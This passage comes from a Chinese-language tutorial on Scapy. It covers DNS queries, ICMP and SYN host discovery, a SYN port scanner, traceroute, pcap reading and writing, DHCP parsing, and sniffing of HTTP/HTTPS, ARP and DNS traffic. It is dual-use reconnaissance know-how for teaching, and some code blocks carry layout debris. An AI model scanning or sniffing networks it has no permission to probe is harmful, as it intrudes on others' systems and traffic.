在前面的代码中，我们可以看到DNS查询包的结构，它是一个通过端口53发送到指定域名服务器和域名的UDP数据包。运行前面的脚本，我们可以看到域名www.python.org的域名服务器。

```
$ sudo python scapy_query_dns.py
Begin emission:
Finished sending 1 packets.
Received 2 packets, got 1 answers, remaining 0 packets
###[ IP ]###
  version   = 4
  ihl       = 5
  tos       = 0x0
  len       = 121
  id        = 57690
  flags     =
  frag      = 0
  ttl       = 122
  proto     = udp
  chksum    = 0x7bd2
  src       = 8.8.8.8
  dst       = 192.168.18.143
  \options   \
###[ UDP ]###
    sport     = domain
    dport     = domain
    len       = 101
    chksum    = 0xbde9
###[ DNS ]###
      id        = 0
      qr        = 1
      opcode    = QUERY
      aa        = 0
      tc        = 0
      rd        = 1
      ra        = 1
      z          = 0
      ad         = 0
      cd         = 0
      rcode      = ok
      qdcount    = 1
      ancount    = 2
      nscount    = 0
      arcount    = 0
      \qd        \n  |###[ DNS Question Record ]###
  |  qname     = 'www.python.org.'
  |  qtype     = A
  |  qclass    = IN
      \an        \n  |###[ DNS Resource Record ]###
  |  rrname    = 'www.python.org.'
  |  type      = CNAME
  |  rclass    = IN
  |  ttl       = 21572
  |  rdlen     = None
  |  rdata     = 'dualstack.python.map.fastly.net.'
  |###[ DNS Resource Record ]###
  |  rrname    = 'dualstack.python.map.fastly.net.'
  |  type      = A
  |  rclass    = IN
  |  ttl       = 2
  |  rdlen     = None
  |  rdata     = 151.101.132.223
      ns         = None
      ar         = None

None
DNS Ans "b'dualstack.python.map.fastly.net.'"
```

## 使用scapy进行网络发现

有多种方法可以检查网络中的活跃主机。例如，使用以下命令，我们可以在IP层创建一个ICMP数据包，并使用`sr1()`方法通过网络发送该数据包：

```
>>> test_icmp = sr1(IP(dst="45.33.32.156")/ICMP())
Begin emission:
Finished sending 1 packets.
.*
Received 2 packets, got 1 answers, remaining 0 packets
```

我们可以使用`display()`方法和`test_icmp`变量查看回复的结果：

```
>>> test_icmp.display()
###[ IP ]###
  version   = 4
  ihl       = 5
  tos       = 0x28
  len       = 28
  id        = 62692
  flags     =
  frag      = 0
  ttl       = 44
  proto     = icmp
  chksum    = 0x795a
  src       = 45.33.32.156
  dst       = 192.168.18.21
  \options   \n###[ ICMP ]###
    type      = echo-reply
    code      = 0
    chksum    = 0x0
    id        = 0x0
    seq       = 0x0
    unused    = ''
```

使用以下脚本，我们可以检查主机是否活跃。你可以在scapy文件夹中的`scapy_icmp_target.py`文件中找到以下代码：

```
import sys
from scapy.all import *
target = sys.argv[1]
icmp = IP(dst=target)/ICMP()
recv = sr1(icmp, timeout=10)
if recv is not None:
    print("Target IP is live")
```

执行前面的脚本时，我们可以在输出中看到关于接收到的数据包的信息。

```
$ sudo python scapy_icmp_target.py 45.33.32.156
Begin emission:
Finished sending 1 packets.
........................................*
Received 60 packets, got 1 answers, remaining 0 packets
Target IP is live
```

另一种可用于检查内部和外部网络中活跃主机的方法是TCP SYN ping方法。你可以在scapy文件夹中的`scapy_tcp_target.py`文件中找到以下代码：

```
from scapy.all import *
target = sys.argv[1]
port = int(sys.argv[2])
ans, unans = sr(IP(dst=target)/TCP(dport=port, flags="S"))
ans.summary()
```

在前面的脚本中，我们使用`sr()`方法发送数据包并接收响应：

```
$ sudo python scapy_tcp_target.py 45.33.32.156 80
Begin emission:
Finished sending 1 packets.
..............*
Received 16 packets, got 1 answers, remaining 0 packets
IP / TCP 192.168.18.21:ftp_data > 45.33.32.156:www_http S ==> IP / TCP
45.33.32.156:www_http > 192.168.18.21:ftp_data SA
```

执行上述脚本时，由于我们收到了响应确认包，因此可以确定目标IP和元数据。

## 使用scapy进行端口扫描和路由追踪

与使用nmap等工具进行端口扫描的方式相同，我们也可以使用scapy执行一个简单的端口扫描器，来告诉我们特定主机和端口是开放、关闭还是被过滤。

### 使用scapy进行端口扫描

在下面的示例中，我们定义了`analyze_port()`方法，它提供主机、端口和`verbose_level`参数。该方法负责发送一个TCP数据包并等待其响应。在处理响应时，目标是检查TCP层中接收到的标志是否对应于端口的开放、关闭或过滤状态。你可以在scapy的`port_scanning`文件夹中的`scapy_port_scan.py`文件中找到以下代码：

```
import sys
from scapy.all import *
import logging
logging.getLogger("scapy.runtime").setLevel(logging.ERROR)
def analyze_port(host, port, verbose_level):
    print("[+] Scanning port %s" % port)
    packet = IP(dst=host)/TCP(dport=port, flags="S")
    response = sr1(packet, timeout=0.5, verbose=verbose_level)
    if response is not None and response.haslayer(TCP):
        if response[TCP].flags == 18:
            print("Port "+str(port)+" is open!")
            sr(IP(dst=target)/TCP(dport=response.sport, flags="R"), timeout=0.5, verbose=0)
        elif response.haslayer(TCP) and response.getlayer(TCP).flags == 0x14:
            print("Port:"+str(port)+" Closed")
    elif response.haslayer(ICMP):
        if(int(response.getlayer(ICMP).type)==3 and int(response.getlayer(ICMP).code) in [1,2,3,9,10,13]):
            print("Port:"+str(port)+" Filtered")
```

在我们的主程序中，我们管理与主机和端口范围相关的参数，以及另一个指示调试级别的参数：

```
if __name__ == '__main__':
    if len(sys.argv) !=5:
        print("usage: %s target startport endport verbose_level" % (sys.argv[0]))
        sys.exit(0)
    target = str(sys.argv[1])
    start_port = int(sys.argv[2])
    end_port = int(sys.argv[3])+1
    verbose_level = int(str(sys.argv[4]))
    print("Scanning "+target+" for open TCP ports\n")
    for port in range(start_port, end_port):
        analyze_port(target, port, verbose_level)
```

在特定主机和端口范围上执行前面的脚本时，它会检查每个端口的状态并在屏幕上显示结果：

```
$ sudo python scapy_port_scan.py scanme.nmap.org 20 23 0
Scanning scanme.nmap.org for open TCP ports
[+] Scanning port 20
Port:20 Closed
[+] Scanning port 21
Port:21 Closed
[+] Scanning port 22
Port 22 is open!
[+] Scanning port 23
Port:23 Closed
Scan complete!
```

我们也可以选择运行脚本，如果使用最后一个参数`verbose_level=1`，则可以显示更高级别的详细信息。

```
$ sudo python scapy_port_scan.py scanme.nmap.org 79 80 1
Scanning scanme.nmap.org for open TCP ports
[+] Scanning port 79
Begin emission:
Finished sending 1 packets.
Received 20 packets, got 1 answers, remaining 0 packets
Port:79 Closed
[+] Scanning port 80
Begin emission:
Finished sending 1 packets.
Received 10 packets, got 1 answers, remaining 0 packets
Port 80 is open!
Scan complete!
```

我们继续分析`traceroute`命令，它可用于查看数据包从源IP到目标IP的路由路径。

### 使用scapy进行路由追踪

当你发送数据包时，每个数据包都有一个TTL属性。这列出了数据包到达目标机器所经过的路由器。当一台机器接收到一个IP数据包时，它会将TTL属性减1，然后将其传递下去。如果数据包的TTL在回复之前耗尽，目标机器将发送一个带有失败消息的ICMP数据包。

Scapy提供了一个内置的路由追踪函数，如下所示：

```
>>> traceroute("45.33.32.156")
Begin emission:
Finished sending 30 packets.
***************************
Received 28 packets, got 28 answers, remaining 2 packets
45.33.32.156:tcp80
1 192.168.18.1 11
3 192.168.210.40 11
4 192.168.209.117 11
6 154.54.61.129 11
7 154.54.85.241 11
8 154.54.82.249 11
9 154.54.6.221 11
10 154.54.42.165 11
11 154.54.5.89 11
12 154.54.41.145 11
13 154.54.44.137 11
14 154.54.43.70 11
```

15 154.54.1.162    11
16 38.142.11.154   11
17 173.230.159.65  11
18 45.33.32.156    SA
19 45.33.32.156    SA
20 45.33.32.156    SA
21 45.33.32.156    SA
22 45.33.32.156    SA
23 45.33.32.156    SA
24 45.33.32.156    SA
25 45.33.32.156    SA
26 45.33.32.156    SA
27 45.33.32.156    SA
28 45.33.32.156    SA
29 45.33.32.156    SA
30 45.33.32.156    SA

(<Traceroute: TCP:13 UDP:0 ICMP:15 Other:0>,
<Unanswered: TCP:2 UDP:0 ICMP:0 Other:0>)

像traceroute这样的工具会发送带有特定TTL值的数据包，然后等待回复再发送下一个数据包，这可能会拖慢整个过程，尤其是在遇到无响应的网络节点时。为了模拟traceroute命令，我们可以发送ICMP数据包并将TTL设置为30，这样数据包就能到达互联网上的任何节点。

TTL值决定了数据包在被路由器丢弃之前可以经过的时间或跳数。当你为数据包分配一个TTL时，它会以秒为单位的数值携带这个数字。每次数据包到达一个路由器时，路由器会将TTL值减1，然后将其传递到链路的下一步：

```
>>> ans,unans = sr(IP(dst="45.33.32.156",ttl=(1,30))/ICMP())
>>> ans.summary(lambda sr:sr[1].sprintf("%IP.src%"))
192.168.18.1
192.168.210.40
10.10.50.51
192.168.209.117
154.54.61.129
154.54.85.241
154.54.82.249
154.54.6.221
154.54.42.165
154.54.5.89
154.54.41.145
154.54.43.70
38.142.11.154
173.230.159.81
154.54.44.137
154.54.1.162
45.33.32.156
```

使用scapy，可以按以下方式构建IP和UDP数据包：

```
>>> from scapy.all import *
>>> ip_packet = IP(dst="google.com", ttl=10)
>>> udp_packet = UDP(dport=40000)
>>> full_packet = IP(dst="google.com", ttl=10) / UDP(dport=40000)
```

要发送数据包，使用`send()`函数：

```
>>> send(full_packet)
```

如上所述，IP数据包包含一个属性（TTL），用于指示数据包的生命周期。这样，每当设备收到一个IP数据包时，它就会将TTL（数据包生命周期）减1，并将其传递给下一台机器。基本上，这是一种确保数据包不会无限循环的巧妙方法。

为了实现traceroute，我们发送一个TTL = i（i = 1,2,3, n）的UDP数据包，并检查响应数据包，以确定是否已到达目的地，以及是否需要为到达的每个主机继续进行跳转。你可以在scapy文件夹内的`scapy_traceroute.py`文件中找到以下代码：

```
from scapy.all import *
host = "45.33.32.156"
for i in range(1, 20):
    packet = IP(dst=host, ttl=i) / UDP(dport=33434)
    # 发送数据包并获取回复
    reply = sr1(packet, verbose=0,timeout=1)
    if reply is None:
        pass
    elif reply.type == 3:
        # 我们已到达目的地
        print("Done!", reply.src)
        break
    else:
        # 我们还在途中
        print("%d hops away: " % i , reply.src)
```

在下面的输出中，我们可以看到执行traceroute脚本的结果。我们的目标是45.33.32.156这个IP地址，我们可以看到到达目标前的每一跳：

```
$ sudo python scapy_traceroute.py
1 hops away:  192.168.18.1
2 hops away:  10.10.50.51
3 hops away:  192.168.210.40
4 hops away:  192.168.209.117
6 hops away:  154.54.61.129
7 hops away:  154.54.85.241
8 hops away:  154.54.82.249
9 hops away:  154.54.6.221
10 hops away:  154.54.42.165
11 hops away:  154.54.5.89
12 hops away:  154.54.41.145
13 hops away:  154.54.44.137
14 hops away:  154.54.43.70
15 hops away:  154.54.1.162
16 hops away:  38.142.11.154
17 hops away:  173.230.159.65
Done!  45.33.32.156
```

默认情况下，数据包通过互联网发送，但数据包所遵循的路径可能会因链路故障或更改提供商连接而变化。一旦数据包被发送到接入提供商，它将被发送到中间路由器，由这些路由器将其传输到目的地。如果中间节点或机器的数量过多，导致数据包生命周期过期，数据包也可能永远无法到达其目的地。

## 使用scapy读取pcap文件

在本节中，你将学习读取pcap文件的基础知识。**PCAP（数据包捕获）**指的是允许你捕获网络数据包以进行处理的API。PCAP格式是标准格式，被TCPDump、WinDump、Wireshark、TShark和Ettercap等知名网络分析工具所使用。Scapy集成了两个处理PCAP文件的函数，这将允许我们读取和写入它们：

- **rdpcap()**：读取并加载一个.pcap文件。
- **wdcap()**：将数据包列表的内容写入一个.pcap文件。

使用`rdpcap()`函数，我们可以读取一个pcap文件并获取一个数据包列表，该列表可以直接从Python中处理：

```
>>> packets = rdpcap('packets.pcap')
>>> packets.summary()
Ether / IP / TCP 10.0.2.15:personal_agent > 10.0.2.2:9170 A / Padding
Ether / IP / TCP 10.0.2.15:personal_agent > 10.0.2.2:9170 PA / Raw
Ether / IP / TCP 10.0.2.2:9170 > 10.0.2.15:personal_agent A
Ether / IP / TCP 10.0.2.2:9170 > 10.0.2.15:personal_agent PA / Raw
Ether / IP / TCP 10.0.2.15:personal_agent > 10.0.2.2:9170 A / Padding
....
>>> packets.sessions()
{'ARP 10.0.2.2 > 10.0.2.15': <PacketList: TCP:0 UDP:0 ICMP:0 Other:2>,
 'IPv6 :: > ff02::16 nh=Hop-by-Hop Option Header': <PacketList: TCP:0 UDP:0 ICMP:0 Other:1>,
 'IPv6 :: > ff02::1:ff12:3456 nh=ICMPv6': <PacketList: TCP:0 UDP:0 ICMP:0 Other:1>,
 'IPv6 fe80::5054:ff:fe12:3456 > ff02::2 nh=ICMPv6': <PacketList: TCP:0 UDP:0 ICMP:0 Other:3>,
 'ARP 10.0.2.15 > 10.0.2.2': <PacketList: TCP:0 UDP:0 ICMP:0 Other:1>,
 'IPv6 fe80::5054:ff:fe12:3456 > ff02::16 nh=Hop-by-Hop Option Header': <PacketList: TCP:0 UDP:0 ICMP:0 Other:1>,
 'TCP 10.0.2.2:9170 > 10.0.2.15:5555': <PacketList: TCP:3338 UDP:0 ICMP:0 Other:0>,
 'TCP 10.0.2.15:5555 > 10.0.2.2:9170': <PacketList: TCP:2876 UDP:0 ICMP:0 Other:0>,
....
>>> packets.show()
17754 Ether / IP / TCP 10.0.2.15:personal_agent > 10.0.2.2:9170 A / Padding
17755 Ether / IP / TCP 10.0.2.15:personal_agent > 10.0.2.2:9170 PA / Raw
17756 Ether / IP / TCP 10.0.2.2:9170 > 10.0.2.15:personal_agent A
17757 Ether / IP / TCP 10.0.2.2:9170 > 10.0.2.15:personal_agent PA / Raw
17758 Ether / IP / TCP 10.0.2.15:personal_agent > 10.0.2.2:9170 A / Padding
```

要详细查看数据包的数据，我们可以遍历数据包列表：

```
>>> for packet in packets:
...     packet.show()
###[ Ethernet ]###
    dst       = ff:ff:ff:ff:ff:ff
    src       = cc:00:0a:c4:00:00
    type      = IPv4
###[ IP ]###
        version   = 4
        ihl       = 5
        tos       = 0x0
        len       = 604
        id        = 5
        flags     =
        frag      = 0
        ttl       = 255
        proto     = udp
        chksum    = 0xb98c
        src       = 0.0.0.0
        dst       = 255.255.255.255
```

也可以像访问数组或列表数据结构一样访问数据包：

```
>>> len(packets)
12
>>> print(packets[0].show())
###[ Ethernet ]###
    dst       = ff:ff:ff:ff:ff:ff
    src       = cc:00:0a:c4:00:00
    type      = IPv4
###[ IP ]###
        version   = 4
        ihl       = 5
        tos       = 0x0
        len       = 604
        id        = 5
        flags     =
        frag      = 0
        ttl       = 255
        proto     = udp
        chksum    = 0xb98c
        src       = 0.0.0.0
        dst       = 255.255.255.255
```

以下方法`get_packet_layer(packet)`允许我们获取数据包的各层：

```
>>> def get_packet_layer(packet):
...     yield packet.name
...     while packet.payload:
...         packet = packet.payload
...         yield packet.name
>>> for packet in packets:
...     layers = list(get_packet_layer(packet))
...     print("/".join(layers))
...
Ethernet/IP/UDP/BOOTP/DHCP options
.............
```

## 读取DHCP请求

许多路由器使用**动态主机配置协议（DHCP）**协议来自动为网络设备分配IP地址。在DHCP中，DHCP客户端（网络设备）首先向**局域网（LAN）**上的所有目的地（广播）发送DHCP发现消息，以查询DHCP服务器（宽带路由器）。

在以下网址，https://www.cloudshark.org/captures/0009d5398f37，你可以获取一个包含DHCP请求的抓包文件示例。

![](img/94718076aff7986b25e38f5571b77c9e_210_0.png)

在许多情况下，DHCP发现消息中的选项包含了客户端的主机名。我们的目标是提取客户端和服务器标识符。你可以在scapy文件夹内的`scapy_dhcp_discover_host.py`文件中找到以下代码：

```
from scapy.all import *
pcap_path = "packets_DHCP.cap"
packets = rdpcap(pcap_path)
for packet in packets:
    try:
        packet.show()
        options = packet[DHCP].options
        for option in options:
            if option[0] == 'client_id':
                client_id = option[1].decode()
            if option[0] == 'server_id':
                server_id = option[1]
                print('ServerID: {} | ClientID: {}'.format(server_id, client_id))
    except IndexError as error:
        print(error)
```

在上面的代码中，我们从文件中读取DHCP数据包，以提取每个数据包的客户端和服务器标识符。你可以在`scapy_read_dhcp_pcap.py`文件中找到以下代码。

```
from scapy.all import *
from collections import Counter
from prettytable import PrettyTable
packets = rdpcap('packets_DHCP.cap')
srcIP=[]
for packet in packets:
    if IP in packet:
        try:
            srcIP.append(packet[IP].src)
        except:
            pass
counter=Counter()
for ip in srcIP:
    counter[ip] += 1
table= PrettyTable(["IP", "Count"])
for ip, count in counter.most_common():
    table.add_row([ip, count])
print(table)
```

在前面的代码中，我们首先使用`rdpcap`函数告诉scapy将PCAP文件中的所有数据包读取到一个列表中。scapy中的数据包包含多个元素；我们只处理数据包的IP数据。每个数据包都有诸如源IP、目标IP、源端口、目标端口、字节数等属性。

前面的脚本使用了一个名为**prettytable**的Python模块，你可以使用以下命令安装它：

```
$ pip install PrettyTable
```

执行前面的脚本时，我们可以看到一个包含IP地址摘要及其计数的表格：

```
$ sudo python read_pcap.py
+---------------+-------+
|      IP       | Count |
+---------------+-------+
| 192.168.0.1   |   6   |
+---------------+-------+
| 192.168.0.3   |   4   |
+---------------+-------+
| 0.0.0.0       |   2   |
+---------------+-------+
```

在前面的示例中，我们读取了一个PCAP文件，并将源IP存储在一个列表中。为此，我们将使用try/except块遍历数据包，因为并非每个数据包都包含我们想要的信息。现在我们有了来自数据包的IP列表，我们将使用计数器来创建计数。接下来，我们将遍历数据并将它们从高到低添加到表格中。

## 写入pcap文件

使用`wrpcap()`函数，我们可以将捕获的数据包存储到pcap文件中。在下面的示例中，我们捕获端口80上用于HTTP传输的TCP数据包，并将这些数据包保存到pcap文件中。你可以在scapy文件夹内的`scapy_write_packets_filter.py`文件中找到以下代码：

```
from scapy.all import *
def sniffPackets(packet):
    if packet.haslayer(IP):
        ip_layer = packet.getlayer(IP)
        packet_src=ip_layer.src
        packet_dst=ip_layer.dst
        print("[+] New Packet: {src} -> {dst}".format(src=packet_src,
        dst=packet_dst))
if __name__ == '__main__':
    interfaces = get_if_list()
    print(interfaces)
    for interface in interfaces:
        print(interface)
    interface = input("Enter interface name to sniff: ")
    print("Sniffing interface " + interface)
    packets = sniff(iface=interface,filter="tcp and (port 443 or port 80)", prn=sniffPackets, count=100)
    wrpcap('packets.pcap',packets)
```

执行前面的脚本时，我们捕获所选网络接口上目标端口为80或443的前100个数据包，并将结果存储在`packets.pcap`文件中。

## 使用scapy进行数据包嗅探

scapy提供的功能之一是嗅探通过接口的网络数据包。让我们创建一个简单的Python脚本来嗅探本地机器网络接口上的流量。scapy提供了一种嗅探数据包并解析其内容的方法：

```
>>> sniff(filter="",iface="any",prn=function,count=N)
```

使用`sniff`函数，我们可以像**tcpdump**或**Wireshark**等工具一样捕获数据包，指定我们要从中收集生成流量的网络接口，以及一个指示我们想要捕获的数据包数量的计数器：

```
>>> packets = sniff (iface = "wlo1", count = 3)
```

现在我们将详细查看`sniff`函数的每个参数。`sniff()`方法的参数如下：

```
>>> help(sniff)
Help on function sniff in module scapy.sendrecv:
sniff(*args, **kwargs)
    Sniff packets and return a list of packets.
    Args:
        count: number of packets to capture. 0 means infinity.
        store: whether to store sniffed packets or discard them
        prn: function to apply to each packet. If something is returned,
             it is displayed.
             --Ex: prn = lambda x: x.summary()
        session: a session = a flow decoder used to handle stream of packets.
                 --Ex: session=TCPSession
                 See below for more details.
        filter: BPF filter to apply.
        lfilter: Python function applied to each packet to determine if
                 further action may be done.
                 --Ex: lfilter = lambda x: x.haslayer(Padding)
        offline: PCAP file (or list of PCAP files) to read packets from,
                 instead of sniffing them
        quiet: when set to True, the process stderr is discarded
                 (default: False).
        timeout: stop sniffing after a given time (default: None).
        L2socket: use the provided L2socket (default: use conf.L2listen).
        opened_socket: provide an object (or a list of objects) ready to use
                 .recv() on.
        stop_filter: Python function applied to each packet to determine if
                 we have to stop the capture after this packet.
                 --Ex: stop_filter = lambda x: x.haslayer(TCP)
```

在上述参数中，我们可以重点介绍`prn`参数，它提供了应用于每个数据包的函数。这个参数将出现在许多其他函数中，并指代一个作为输入参数的函数。对于`sniff()`函数，这个函数将应用于每个捕获的数据包。

这样，每次`sniff()`函数拦截到一个数据包时，它都会以拦截到的数据包作为参数调用此函数。这个功能赋予我们强大的能力；例如，我们可以构建一个脚本，拦截所有通信并将网络中检测到的所有主机存储起来：

```
>>> packets = sniff(filter="tcp", iface="wlo1", prn=lambda x:x.summary())
Ether / IP / TCP 52.16.152.198:https > 192.168.18.21:34662 A
Ether / IP / TCP 52.16.152.198:https > 192.168.18.21:34662 PA / Raw
Ether / IP / TCP 52.16.152.198:https > 192.168.18.21:34662 PA / Raw
Ether / IP / TCP 192.168.18.21:34662 > 52.16.152.198:https A
Ether / IP / TCP 192.168.18.21:54230 > 54.78.134.154:https PA / Raw
...
```

Scapy还支持**伯克利数据包过滤器（BPF）**格式。这是一种用于对网络数据包应用过滤器的标准格式。这些过滤器可以应用于一组特定的数据包，或者直接应用于活动捕获。我们可以格式化`sniff()`的输出，使其恰好适应我们想要查看的数据。我们将使用激活的过滤器`"tcp and (port 443 or port 80)"`来捕获HTTP和HTTPS流量，并通过使用`prn = lambda x: x.sprintf`，我们可以按以下格式打印数据包：

- 源IP和源端口
- 目标IP和目标端口
- TCP标志
- TCP段的有效载荷

在下面的示例中，我们使用`sniff()`方法，`prn`参数指定了前面的格式。你可以在scapy文件夹内的`sniff_packets_filter.py`文件中找到以下代码。

```
from scapy.all import *
if __name__ == '__main__':
    interfaces = get_if_list()
    print(interfaces)
    for interface in interfaces:
        print(interface)
    interface = input("Enter interface name to sniff: ")
    print("Sniffing interface " + interface)
    sniff(iface=interface,filter="tcp and (port 443 or port 80)",
    prn=lambda x:x.sprintf("%.time% %-15s,IP.src% -> %-15s,IP.dst% %IP.chksum% %03xr,IP.proto% %r,TCP.flags%"))
```

在下面的示例中，我们使用`sniff()`方法，它接受一个参数，即你想要捕获数据包的接口，`filter`参数用于指定你想要过滤哪些数据包。`prn`参数指定要调用哪个函数，并将数据包作为参数发送给该函数。在本例中，我们的自定义函数名为`sniffPackets()`。你可以在scapy文件夹内的`sniff_packets_filter_function.py`文件中找到以下代码：

```
from scapy.all import *
def sniffPackets(packet):
    if packet.haslayer(IP):
        ip_layer = packet.getlayer(IP)
        packet_src=ip_layer.src
        packet_dst=ip_layer.dst
        print("[+] New Packet: {src} -> {dst}".format(src=packet_src,
        dst=packet_dst))
if __name__ == '__main__':
    interfaces = get_if_list()
    print(interfaces)
    for interface in interfaces:
```

print(interface)
interface = input("请输入要嗅探的网络接口名称：")
print("正在嗅探接口 " + interface)
sniff(iface=interface,filter="tcp and (port 443 or port 80)",prn=sniffPackets)

在前面使用 `sniffPackets()` 函数的代码中，我们检查嗅探到的数据包是否包含 IP 层；如果包含 IP 层，我们就存储该数据包的源地址、目标地址和 TTL 值，并将它们打印出来。

使用 `haslayer()` 方法，我们可以检查数据包是否包含特定层。在下面的示例中，我们比较数据包是否具有相同的 IP 层，并且目标 IP 或源 IP 是否等于我们正在捕获的数据包中的 IP 地址。

```python
>>> ip = "192.168.0.1"
>>> for packet in packets:
>>>     if packet.haslayer(IP):
>>>         src = packet[IP].src
>>>         dst = packet[IP].dst
>>>         if (ip == dst) or (ip == src):
>>>             print("matched ip")
```

在下面的示例中，我们展示了如何对捕获的数据包应用自定义操作。我们定义了一个 `customAction()` 方法，它以一个数据包作为参数。对于 `sniff()` 函数捕获的每个数据包，我们调用此方法并递增 `packetCount` 变量。你可以在 scapy 文件夹内的 `sniff_packets_customAction.py` 文件中找到以下代码：

```python
from scapy.all import *
packetCount = 0
def customAction(packet):
    global packetCount
    packetCount += 1
    return "{} {} -> {}".format(packetCount, packet[0][1].src,packet[0][1].dst)
sniff(filter="ip",prn=customAction)
```

通过运行上述脚本，我们可以看到数据包编号以及源和目标 IP 地址。

```
$ sudo python sniff_packets_customAction.py
1 192.168.18.21 -> 151.101.134.49
2 192.168.18.21 -> 18.202.191.241
3 192.168.18.21 -> 151.101.133.181
4 192.168.18.21 -> 13.248.245.213
...........
```

我们继续分析在接口上交换的 ARP 数据包。**地址解析协议（ARP）** 是一种在数据链路层与硬件接口通信并为上层提供服务的协议。

请注意用于将 IP 地址解析为 MAC 地址以确保与本机通信的 ARP 表的存在。此时，我们可以使用 `sniff()` 函数和 `arp` 过滤器来监控 ARP 数据包。你可以在 scapy 文件夹内的 `sniff_packets_arp.py` 文件中找到以下代码：

```python
from scapy.all import *
def arpDisplay(packet):
    if packet.haslayer(ARP):
        if packet[ARP].op == 1: #request
            print("Request: {} is asking about {}".format(packet[ARP].psrc,packet[ARP].pdst))
        if packet[ARP].op == 2: #response
            print("Response: {} has MAC address {}".format(packet[ARP].hwsrc,packet[ARP].psrc))
sniff(iface="wlo1",prn=arpDisplay, filter="arp", store=0, count=10)
```

通过执行 `arp -help` 命令，我们可以看到它提供的选项：

```
$ arp -help
Usage:
  arp [-vn]  [<HW>] [-i <if>] [-a] [<hostname>]             <-Display ARP cache
  arp [-v]         [-i <if>] -d  <host> [pub]                <-Delete ARP entry
  arp [-vnD] [<HW>] [-i <if>] -f  [<filename>]              <-Add entry from file
  arp [-v]   [<HW>] [-i <if>] -s  <host> <hwaddr> [temp]    <-Add entry
  arp [-v]   [<HW>] [-i <if>] -Ds <host> <if> [netmask <nm>] pub
```

| 选项 | 描述 |
| :--- | :--- |
| -a | 以替代（BSD）样式显示（所有）主机 |
| -e | 以默认（Linux）样式显示（所有）主机 |
| -s, --set | 设置新的 ARP 条目 |
| -d, --delete | 删除指定的条目 |
| -v, --verbose | 详细模式 |
| -n, --numeric | 不解析名称 |
| -i, --device | 指定网络接口（例如 eth0） |
| -D, --use-device | 从给定设备读取 <hwaddr> |
| -A, -p, --protocol | 指定协议族 |
| -f, --file | 从文件或 /etc/ethers 读取新条目 |

<HW>=使用 '-H <hw>' 指定硬件地址类型。默认：ether
可能的硬件类型列表（支持 ARP）：
	ash (Ash) ether (Ethernet) ax25 (AMPR AX.25)
	netrom (AMPR NET/ROM) rose (AMPR ROSE) arcnet (ARCnet)
	dlci (Frame Relay DLCI) fddi (Fiber Distributed Data Interface) hippi (HIPPI)
	irda (IrLAP) x25 (generic X.25) infiniband (InfiniBand)
	eui64 (Generic EUI-64)

使用以下命令，我们可以显示从指定接口看到的所有主机的 MAC 和 IP 地址：

```
$ arp -e
Address                  HWtype  HWaddress           Flags Mask Iface
_gateway                 ether   f4:1d:6b:dd:14:d0   C      wlo1
$ arp -a
_gateway (192.168.18.1) at f4:1d:6b:dd:14:d0 [ether] on wlo1
```

通过运行上述脚本，我们可以看到 ARP 请求和响应：

```
$ sudo python sniff_packets_arp.py
Request: 192.168.18.1 is asking about 192.168.18.21
Response: a4:4e:31:d8:c2:80 has MAC address 192.168.18.21
```

在下面的示例中，我们展示了如何定义在进行 DNS 请求时每次获得 UDP 类型数据包时将执行的函数。你可以在 scapy 文件夹内的 `sniff_packets_DNS.py` 文件中找到以下代码。

```python
from scapy.all import *
def count_dns_request(packet):
    if DNSQR in packet:
        print(packet.summary())
        print(packet.show())
sniff(filter="udp and port 53",prn=count_dns_request,count=100)
```

在前面的代码中，我们定义了 `count_dns_request(packet)` 方法，当 scapy 找到带有 UDP 协议和端口 53 的数据包时会调用此方法。此方法检查数据包是否为 DNS 请求。在这种情况下，它使用 `summary()` 和 `show()` 方法显示有关数据包的信息。执行前面的脚本时，我们可以看到 DNS 数据包，对于每个数据包，我们都能看到以太网、IP、UDP 和 DNS 层的信息。

```
$ sudo python sniff_packets_DNS.py
Ether / IP / UDP / DNS Ans "b'ukc-word-edit.wac.trafficmanager.net.b-0016.b-dc-msedge.net.b-0016.b-msedge.net.'"
###[ Ethernet ]### 
  dst       = a4:4e:31:d8:c2:80
  src       = f4:1d:6b:dd:14:d0
  type      = IPv4
###[ IP ]### 
    version   = 4
    ihl       = 5
    tos       = 0x0
    len       = 221
    id        = 35150
    flags     = DF
    frag      = 0
    ttl       = 64
    proto     = udp
    chksum    = 0xb5b
    src       = 192.168.18.1
    dst       = 192.168.18.21
    \options   ",
            "bbox": [0.13, 0.44, 0.87, 0.89
```

### [ UDP ]###
        sport     = domain
        dport     = 51191
        len       = 201
        chksum    = 0xe7e0

### [ DNS ]###
        id        = 2958
        qr        = 1
        opcode    = QUERY
        aa        = 0
        tc        = 0
        rd        = 1
        ra        = 1
        z         = 0
        ad        = 0
        cd        = 0
        rcode     = ok
        qdcount   = 1
        ancount   = 3
        nscount   = 0
        arcount   = 0
        \qd       \n            |### [ DNS Question Record ]###
            |  qname     = 'ukc-word-edit.officeapps.live.com.'
            |  qtype     = A
            |  qclass    = IN
        \an       \n            |### [ DNS Resource Record ]###
            |  rrname    = 'ukc-word-edit.officeapps.live.com.'
            |  type      = CNAME
            |  rclass    = IN
            |  ttl       = 178
            |  rdlen     = None
            |  rdata     = 'ukc-word-edit.wac.trafficmanager.net.b-0016.b-dc-msedge.net.b-0016.b-msedge.net.'
            |### [ DNS Resource Record ]###
            |  rrname    = 'ukc-word-edit.wac.trafficmanager.net.b-0016.b-dc-msedge.net.b-0016.b-msedge.net.'
| type = CNAME
| rclass = IN
| ttl = 29
| rdlen = None
| rdata = 'b-0016.b-msedge.net.'
|### [ DNS Resource Record ]###
| rrname = 'b-0016.b-msedge.net.'
| type = A
| rclass = IN
| ttl = 145
| rdlen = None
| rdata = 13.107.6.171
ns = None
ar = None
```

我们可以改进前面的脚本，以捕获 DNS 数据包并获取被查询的域名。以下脚本包含网络分析器的实现，它捕获所有 DNS 请求并返回一个域名列表。你可以在 scapy 文件夹内的 `scapy_dns_sniffer.py` 文件中找到以下代码：

```python
from scapy.all import sniff, DNSQR
number_dns_queries = 0
dns_domains = []
def count_dns_request(packet):
    global number_dns_queries
    if DNSQR in packet:
        number_dns_queries += 1
        if packet[DNSQR].qname not in dns_domains:
            dns_domains.append(packet[DNSQR].qname)
```

在上面的代码中，我们统计 DNS 数据包并将结果存储在全局变量 `number_dns_queries` 中。我们还将通过访问每个数据包的 `name` 属性获得的域名服务器名称存储在 `dns_domains` 列表中。

我们继续主程序，在其中使用 `sniff()` 方法捕获端口 53 上的 UDP 类型数据包。捕获完成后，我们显示存储在上述全局变量中的结果。

```python
def main():
```

print("[*] 正在执行DNS嗅探器...")
print("[*] 使用 Ctrl+C 停止程序并查看结果...")
try:
